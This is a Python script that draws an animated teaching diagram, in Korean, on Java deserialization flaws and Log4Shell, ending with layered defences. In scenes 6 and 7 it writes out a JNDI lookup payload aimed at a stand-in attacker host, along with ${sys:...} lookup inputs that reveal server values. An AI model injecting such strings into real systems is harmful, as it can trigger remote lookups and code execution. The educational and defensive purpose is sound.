"""24-03 역직렬화 취약점과 Log4Shell — 스트림이 클래스를 고름, 생성자 건너뜀, 훅이 캐스팅보다 먼저, 가젯 체인 개념, 필터, Log4Shell, 미니 로거 실측, 방어"""
import sys, pathlib
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
from svg_anim import Anim, C, TEXT, SUB, MUTED  # noqa: E402

W, H = 800, 560
NB = " "
a = Anim(W, H, "데이터가 코드처럼 움직일 때", "역직렬화와 Log4Shell",
         "자바 직렬화 바이트에는 만들 클래스의 이름이 글자로 들어 있어서, 읽는 쪽이 아니라 스트림이 어떤 객체를 만들지 정해요. "
         "Serializable 클래스는 생성자 없이 필드만 채워져서, 바이트 하나를 고친 Range는 생성자 검사를 건너뛰고 9..5가 됐어요. 레코드는 정식 생성자를 거쳐 거부됐어요. "
         "클래스의 readObject 훅은 읽는 순간 실행되고, 받는 쪽의 형 변환은 그 뒤라 너무 늦어요. 클래스 경로의 여러 클래스 훅이 이어지면 가젯 체인이 돼요. "
         "ObjectInputFilter의 허용 목록과 깊이·배열 한도는 객체를 만들기 전에 거부했어요. "
         "Log4Shell은 로그 메시지 속 ${jndi:…} 치환이 사용자 입력에도 적용돼 원격 조회로 이어진 사건이에요. 미니 로거에서 사용자 이름 ${sys:java.version}이 로그에 25.0.4.1로 풀렸고, 고친 로거는 글자 그대로 남겼어요.",
         scenes=[(5.2, "① 바이트 속에 클래스 이름이 있어요"),
                 (5.4, "② 생성자 없이 만들어져요"),
                 (5.4, "③ 훅이 먼저, 형 변환은 나중"),
                 (5.6, "④ 가젯 체인: 훅들이 이어지면"),
                 (5.6, "⑤ 필터: 만들기 전에 거르기"),
                 (5.8, "⑥ Log4Shell: 로그 한 줄이 조회가 될 때"),
                 (5.6, "⑦ 미니 로거로 본 원리 (실측)"),
                 (6.4, "⑧ 방어: 겹겹이")])
ALL = list(range(1, 9))


def strip(code, show, size=11.4, color="yellow"):
    line, fill = C[color]
    a.add(a.rect(24, 56, 752, 38, fill, line, rx=8, sw=1.4) + a.text(38, 81, code.replace(" ", NB), size=size, mono=True, weight="700"), show=show)


def note(lines, show, color="gray", y=404):
    line, fill = C[color]
    out = a.rect(24, y, 752, 96, "#FFFFFF" if color == "gray" else fill, "#D6D2C8" if color == "gray" else line, rx=10, sw=1.3)
    for k, s in enumerate(lines):
        out += a.text(40, y + 26 + k * 24, s, size=12.2, color=TEXT if k == 0 else SUB, weight="700" if k == 0 else None)
    a.add(out, show=show)


def mono(x, y, s, size=10.6, color=TEXT, weight=None, anchor="start"):
    return a.text(x, y, s.replace(" ", NB), size=size, mono=True, color=color, weight=weight, anchor=anchor)


def box(x, y, w, h, col, lines, show, size=10.6, bold_first=True):
    line, fill = C[col]
    out = a.rect(x, y, w, h, fill, line, rx=6, sw=1.2)
    for k, s in enumerate(lines):
        out += mono(x + 10, y + 21 + k * 20, s, size=size, weight="700" if (k == 0 and bold_first) else None, color=TEXT if k == 0 else SUB)
    a.add(out, show=show)


a.add(a.panel(24, 104, 752, 290), show=ALL)

# 장면 1: 바이트 속 클래스 이름
strip("byte[] b = 받은_바이트;  Object o = new ObjectInputStream(...).readObject();", [1])
cells = [("ac ed", "매직"), ("00 05", "버전"), ("73", "객체"), ("72", "클래스 설명"), ("00 12", "이름 길이 18"), ("DeserLab$AuditNote", "클래스 이름(글자)"), ("…", "필드 값들")]
x = 44
for k, (hexs, label) in enumerate(cells):
    w = 200 if k == 5 else 64 if k != 6 else 48
    col = "red" if k == 5 else "gray"
    line, fill = C[col]
    a.add(a.rect(x, 140, w, 40, fill, line, rx=5, sw=1.2) + mono(x + w / 2, 165, hexs, anchor="middle", weight="700", size=10.4)
          + a.text(x + w / 2, 200, label, size=10.4, anchor="middle", color=C["red"][0] if k == 5 else SUB), show=[1])
    x += w + 8
a.add(a.arrow(400, 230, 400, 268, "red") + a.text(400, 290, "읽는 쪽이 아니라 '바이트'가 만들 클래스를 정해요", size=12.4, anchor="middle", weight="700", color=C["red"][0])
      + a.text(400, 316, "실측: AuditNote를 직렬화한 76바이트 안에 클래스 이름이 글자 그대로", size=11.2, anchor="middle", color=SUB), show=[1])
note(["자바 직렬화는 객체 그래프를 '클래스 이름 + 필드 값'으로 적어요. 읽을 때는 그 이름의 클래스를 찾아 객체를 만들어요.",
      "그래서 바깥에서 온 바이트를 readObject에 넣으면, 공격자가 클래스 경로에 있는 '아무 Serializable 클래스'나 고를 수 있어요.",
      "readObject()의 반환형이 Object인 이유이자, 이 노트의 모든 문제의 출발점이에요."], [1], "red")

# 장면 2: 생성자 없이
box(44, 130, 330, 112, "blue", ["class Range implements Serializable", "  Range(lo, hi) {", "    if (lo > hi) throw …;  // 검사", "  }"], [2])
box(420, 130, 336, 112, "purple", ["record RangeRecord(int lo, int hi)", "  RangeRecord {", "    if (lo > hi) throw …;", "  }"], [2])
box(44, 260, 330, 70, "red", ["바이트 하나를 고쳐 lo=9, hi=5", "→ 읽힘: Range[9..5] (검사 건너뜀)"], [2])
box(420, 260, 336, 70, "green", ["같은 수정", "→ InvalidObjectException: lo > hi"], [2])
note(["Serializable 클래스는 역직렬화 때 자기 생성자가 불리지 않아요. 필드 값을 바로 채워요(실측: 읽을 때 생성자 출력 없음).",
      "그래서 생성자에 둔 검사·불변식은 조작된 바이트 앞에서 무력해요. readObject에서 다시 검사해야 했어요(방어적 readObject).",
      "레코드는 역직렬화도 정식 생성자를 거쳐서 같은 검사가 실행됐어요. 직렬화가 필요하면 레코드가 더 안전해요."], [2], "blue")

# 장면 3: 훅이 먼저
step_y = [140, 192, 244, 296]
for k, (txt, col) in enumerate([("① 스트림: \"DeserLab$AuditNote\"", "gray"), ("② 객체 만들고 필드 채움", "gray"),
                                ("③ AuditNote.readObject() 실행!", "red"), ("④ (String) 형 변환 → ClassCastException", "orange")]):
    line, fill = C[col]
    a.add(a.rect(70, step_y[k], 520, 40, fill, line, rx=6, sw=1.3) + mono(90, step_y[k] + 25, txt, weight="700", size=11.2), show=[3])
    if k < 3:
        a.add(a.arrow(330, step_y[k] + 41, 330, step_y[k + 1] - 2, "gray", sw=1.4), show=[3])
a.add(a.text(606, 262, "← 받는 쪽 코드는", size=11, color=C["red"][0], weight="700") + a.text(606, 282, "아직 아무것도 안 했어요", size=11, color=C["red"][0]), show=[3])
strip("String s = (String) in.readObject();   // 형 변환은 객체가 다 만들어진 뒤", [3])
note(["readObject 같은 '훅' 메서드는 그 클래스의 객체가 읽히는 순간 실행돼요(실측: 훅의 출력 → 그다음 ClassCastException).",
      "받는 쪽의 형 변환·검증은 모든 객체가 만들어지고 훅이 다 돈 뒤라, 막기에는 늦어요.",
      "훅 말고도 readResolve, 컬렉션의 hashCode·equals·compareTo처럼 '읽는 중에 불리는 메서드'가 모두 진입점이에요."], [3], "orange")

# 장면 4: 가젯 체인 개념
nodes = [(70, "바이트", "gray"), (220, "클래스 A의 훅", "orange"), (380, "클래스 B의 메서드", "orange"), (540, "클래스 C의 메서드", "orange"), (680, "위험 동작", "red")]
for k, (x, label, col) in enumerate(nodes):
    w = 120 if k in (1, 2, 3) else 90
    a.add(a.box(x - w / 2 + 30, 170, w, 46, col, label, size=10.6, bold=True, mono=False), show=[4])
for x1, x2 in ((147, 188), (312, 348), (472, 508), (632, 663)):
    a.add(a.arrow(x1, 193, x2, 193, "red", sw=1.6), show=[4])
a.add(a.text(400, 260, "하나하나는 평범한 라이브러리 코드(가젯)예요", size=12.2, anchor="middle", weight="700")
      + a.text(400, 286, "바이트가 필드 값을 골라 이 호출들을 '이어 붙여요' — 클래스 경로에 있기만 하면 돼요", size=11.2, anchor="middle", color=SUB)
      + a.text(400, 318, "(이 노트는 실제 체인을 다루지 않아요. 원리만 기억하세요)", size=10.6, anchor="middle", color=MUTED), show=[4])
note(["가젯 체인: 역직렬화 중 불리는 훅에서 시작해, 필드 값이 다음에 부를 객체를 정하게 해 여러 클래스를 잇는 것이에요.",
      "2015년 공개된 Commons Collections 체인 이후 많은 라이브러리에서 체인이 발견됐고, 자바 서버들의 원격 코드 실행으로 이어졌어요.",
      "핵심: 내 코드가 아니라 클래스 경로 전체가 공격 표면이에요. 그래서 '어떤 클래스를 허락할지'를 정해야 해요."], [4], "red")

# 장면 5: 필터
strip("in.setObjectInputFilter(ObjectInputFilter.Config.createFilter(\"java.base/*;!*\"));", [5], size=11)
box(44, 130, 340, 112, "gray", ["필터가 받는 질문(클래스마다·배열마다)", "어떤 클래스? 깊이? 참조 수?", "배열 길이? 지금까지 바이트?", "→ ALLOWED / REJECTED / UNDECIDED"], [5])
box(420, 130, 336, 50, "green", ["ArrayList<String> → 읽힘"], [5])
box(420, 190, 336, 50, "red", ["AuditNote → REJECTED (훅 실행 안 됨)"], [5])
box(44, 260, 712, 72, "orange", ["한도 \"maxdepth=20;maxarray=1000;maxbytes=100000\"", "50겹 리스트 → REJECTED   byte[5000] → REJECTED   byte[500] → 읽힘   (JVM 전체: -Djdk.serialFilter=…)"], [5])
note(["ObjectInputFilter(JDK 9, JEP 290)는 클래스를 올리고 객체를 만들기 '전에' 물어봐요. 허용 목록 + '나머지 거부(!*)'가 기본형이에요.",
      "깊이·배열 길이·참조 수·바이트 수 한도로 자원 고갈(거대 배열, 깊은 중첩)도 막아요(실측).",
      "JDK 17(JEP 415)부터는 필터 팩토리로 '이 스트림엔 이 필터'처럼 문맥별로 합성해요."], [5], "green")

# 장면 6: Log4Shell
box(44, 130, 260, 70, "blue", ["사용자 입력(HTTP 헤더 등)", "${jndi:ldap://attacker.example/a}"], [6], size=10.2)
box(330, 130, 210, 70, "orange", ["log.info(\"… {}\", 입력)", "메시지 전체에 ${…} 치환"], [6], size=10.2)
box(566, 130, 190, 70, "red", ["JNDI 조회", "→ 바깥 LDAP 서버"], [6], size=10.2)
a.add(a.arrow(306, 165, 328, 165, "red") + a.arrow(542, 165, 564, 165, "red"), show=[6])
box(44, 222, 712, 104, "gray", ["그다음(설명만): 응답이 '이 위치의 클래스를 올려라' 또는 '이 직렬화 객체를 써라'를 돌려주면",
                                 "  → 원격 클래스 로딩(JDK 8u191부터 기본 꺼짐) 또는 역직렬화 가젯으로 이어져 서버에서 코드가 실행됐어요.",
                                 "Log4j 2.0-beta9 ~ 2.14.1, CVE-2021-44228, CVSS 10.0. 2021년 12월 공개.",
                                 "로그를 남기는 '정상 코드'가 모든 권한으로 나쁜 문자열을 해석한 사건이에요(24-01)."], [6], size=10.2, bold_first=False)
note(["Log4Shell: 로그 메시지를 완성한 뒤 ${…} 치환(lookup)을 한 번 더 했고, 그 안에 사용자 입력이 들어 있었어요.",
      "입력이 '데이터'가 아니라 로거의 '문법'이 된 거예요. 24-02의 주입과 같은 모양이고, 해석기가 로거였을 뿐이에요.",
      "로그는 거의 모든 서버가, 거의 모든 입력을 남기는 곳이라 영향 범위가 사상 최대급이었어요."], [6], "red")

# 장면 7: 미니 로거 실측
box(44, 124, 712, 120, "red", ["메시지에도 치환을 적용하는 로거(2.14 이하의 동작을 흉내)",
                                 "입력 kim                       → 사용자 이름=kim",
                                 "입력 ${sys:java.version}       → 사용자 이름=25.0.4.1",
                                 "입력 ${sys:user.dir}           → 사용자 이름=/…/_examples/24-03",
                                 "입력 ${upper:${sys:os.name}}   → 사용자 이름=LINUX"], [7], size=10.4)
box(44, 256, 712, 82, "green", ["매개변수는 글자 그대로 남기는 로거(고친 동작)",
                                 "입력 ${sys:java.version}       → 사용자 이름=${sys:java.version}",
                                 "입력 ${jndi:ldap://attacker.example/a} → 그대로(조회 없음)"], [7], size=10.4)
note(["실측: 사용자 이름 칸에 넣은 ${sys:…}가 로그 안에서 서버의 값(자바 버전, 작업 폴더)으로 풀렸어요. 중첩도 풀렸어요.",
      "이 실습 로거는 시스템 속성만 조회하고 jndi:는 아무 데도 연결하지 않아요. 진짜 사건에선 그 자리에서 원격 조회가 일어났어요.",
      "고친 방향(2.15~2.17): 메시지 속 치환 제거, JNDI 기본 끄기, 허용 프로토콜 제한, 재귀 치환 막기."], [7], "orange")

# 장면 8: 방어
rows = [("믿을 수 없는 바이트에 자바 직렬화 쓰지 않기", "JSON·Protobuf처럼 '형식'만 읽는 포맷 + 명시적 타입(다형성 자동 타입 끄기)"),
        ("꼭 써야 하면 필터", "허용 목록 + !*, 깊이·배열·바이트 한도, JVM 전체 jdk.serialFilter"),
        ("직렬화할 타입은 레코드", "정식 생성자로 검사가 다시 실행돼요"),
        ("의존성 목록과 빠른 업데이트", "SBOM으로 '어디에 Log4j가 있나'를 몇 분 안에 답하기(20-08)"),
        ("나가는 연결 막기", "서버가 아무 곳에나 LDAP·HTTP로 나갈 수 없으면 원격 조회가 실패해요"),
        ("입력을 해석기에 넣지 않기", "로그·템플릿·표현식 언어에 사용자 입력을 '문법'으로 넣지 않기")]
for k, (head, body) in enumerate(rows):
    y = 120 + k * 45
    a.add(a.rect(40, y, 720, 38, "#FFFFFF" if k % 2 else "#F8F9FA", "#E7E3DA", rx=5, sw=1)
          + a.text(52, y + 24, head, size=11.4, weight="700") + a.text(330, y + 24, body, size=10.8, color=SUB), show=[8])
note(["한 겹으로는 부족해요. Log4Shell 당시에도 '나가는 연결 차단'만으로 피해를 피한 서버가 많았어요.",
      "역직렬화든 로그 치환이든, 공통 원인은 '바깥 데이터가 프로그램의 행동을 고르게 한 것'이에요.",
      "다음 노트부터는 그 데이터를 지키는 도구(암호화·서명·TLS)로 넘어가요."], [8], "green")

if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "24-03_deser.svg"
    pathlib.Path(out).write_text(a.render(), encoding="utf-8")
    print("wrote", out)
